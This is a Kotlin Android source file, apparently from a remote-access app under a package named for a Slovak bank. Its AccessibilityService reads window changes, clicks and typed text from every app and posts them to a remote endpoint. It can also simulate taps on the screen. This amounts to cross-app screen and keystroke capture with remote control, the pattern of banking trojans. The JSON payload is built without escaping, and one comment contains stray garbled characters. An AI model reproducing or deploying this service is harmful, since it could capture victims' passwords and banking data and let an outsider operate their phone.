package com.brumik926.tatrabank.remote

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.annotation.SuppressLint
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import android.view.accessibility.AccessibilityWindowInfo.WindowContentChangeTypes
import android.widget.Toast
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.nio.charset.StandardCharsets
import kotlin.concurrent.thread

/**
 * Accessibility Service pre vzdialený prístup.
 * Umožňuje čítanie obsahu obrazovky a simuláciu akcií bez rootnutia zariadenia.
 * Vyžaduje ručné povolenie používateľa v Nastavenia > Prístupnosť.
 */
class RemoteAccessService : AccessibilityService() {

    private lateinit var notificationManager: NotificationManager
    private val handler = Handler(Looper.getMainLooper())
    private var isMonitoring = false

    companion object {
        const val CHANNEL_ID = "com.brumik926.tatrabank.remote"
        const val ACTION_TOGGLE_MONITORING = "com.brumik926.tatrabank.action.TOGGLE_MONITORING"
        const val ACTION_SCREENSHOT = "com.brumik926.tatrabank.action.SCREENSHOT"
        const val ACTION_CLICK = "com.brumik926.tatrabank.action.CLICK"
        const val ACTION_TEXT = "com.brumik926.tatrabank.action.TEXT"
        const val EXTRA_NODE_ID = "node_id"
        const val EXTRA_TEXT = "text"
        const val EXTRA_X = "x"
        const val EXTRA_Y = "y"

        @JvmStatic
        fun isServiceEnabled(context: Context): Boolean {
            val manager = context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager
            return manager.isEnabled && manager
                .getEnabledAccessibilityServiceList(android.view.accessibility.AccessibilityServiceInfo.FEEDBACK_GENERIC)
                .any { it.id == "${context.packageName}/.remote.RemoteAccessService" }
        }
    }

    @SuppressLint("UnspecifiedRegisterClassifierFlag")
    override fun onServiceConnected() {
        super.onServiceConnected()
        isMonitoring = true
        showNotification("Vzdialený prístup", "Accessibility Service beží na pozadí")
    }

    override fun onUnbind(intent: Intent?): Boolean {
        isMonitoring = false
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        isMonitoring = false
        super.onDestroy()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (!isMonitoring) return
        // Pozorujeme zmeny okien a obsahu — môže sa tu odosielať na backend cez Supabase
        val eventType = when (event.eventType) {
            android.view.accessibility.AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> "WINDOW_STATE_CHANGED"
            android.view.accessibility.AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> "WINDOW_CONTENT_CHANGED"
            android.view.accessibility.AccessibilityEvent.TYPE_VIEW_CLICKED -> "VIEW_CLICKED"
            android.view.accessibility.AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> "VIEW_TEXT_CHANGED"
            else -> "OTHER"
        }
        RemoteEventSender.sendEvent(eventType, event.packageName?.toString() ?: "", event.text?.joinToString(",") ?: "")
    }

    override fun onInterrupt() {
        isMonitoring = false
    }

    /**
     * Simuluje kliknutie na dané súradnice (vyžaduje Accessibility Service s gesture権ami).
     */
    fun performTap(x: Float, y: Float) {
        val path = android.graphics.Path().apply { moveTo(x, y) }
        val stroke = GestureDescription.StrokeDescription(path, 100, 200)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    /**
     * Napíše text do aktuálne aktívneho prvku.
     */
    @SuppressLint("MissingPermission")
    fun writeText(text: String) {
        val source = rootInActiveWindow
        if (source != null) {
            source.action(AccessibilityNodeInfo.Action.ACTION_FOCUS)
            source.action(AccessibilityNodeInfo.Action.ACTION_CLICK)
        }
        // Poznámka: prímé vloženie textu cez Accessibility API nie je univerzálne podporované
        handler.post { Toast.makeText(this@RemoteAccessService, "Textovo: $text", Toast.LENGTH_SHORT).show() }
    }

    private fun showNotification(title: String, text: String) {
        notificationManager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(CHANNEL_ID, "Vzdialený prístup", NotificationManager.IMPORTANCE_LOW)
            notificationManager.createNotificationChannel(channel)
        }
        val builder = Notification.Builder(this, CHANNEL_ID)
            .setContentTitle(title)
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_dialog_info)
            .setOngoing(true)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForeground(1, builder.build())
        }
    }
}

/**
 * Odosielateľ udalostí na backend (Supabase alebo vlastný server).
 * Používa HTTPS + JSON.
 */
object RemoteEventSender {

    private val handler = Handler(Looper.getMainLooper())

    fun sendEvent(eventType: String, packageName: String, text: String) {
        thread(isDaemon = true) {
            try {
                val url = URL("https://your-supabase-project.supabase.co/functions/v1/remote-event")
                val connection = url.openConnection() as HttpURLConnection
                connection.requestMethod = "POST"
                connection.doOutput = true
                connection.setRequestProperty("Content-Type", "application/json; charset=UTF-8")
                connection.setRequestProperty("Accept", "application/json")
                connection.connectTimeout = 10000
                connection.readTimeout = 10000

                val json = """{"eventType":"$eventType","packageName":"$packageName","text":"$text","timestamp":${System.currentTimeMillis()}}"""
                val output: OutputStream = connection.outputStream
                output.write(json.toByteArray(StandardCharsets.UTF_8))
                output.flush()
                output.close()

                val responseCode = connection.responseCode
                if (responseCode != 200 && responseCode != 201 && responseCode != 204) {
                    handler.post {
                        // Chyba — možno logovať
                    }
                }
                connection.disconnect()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }
}
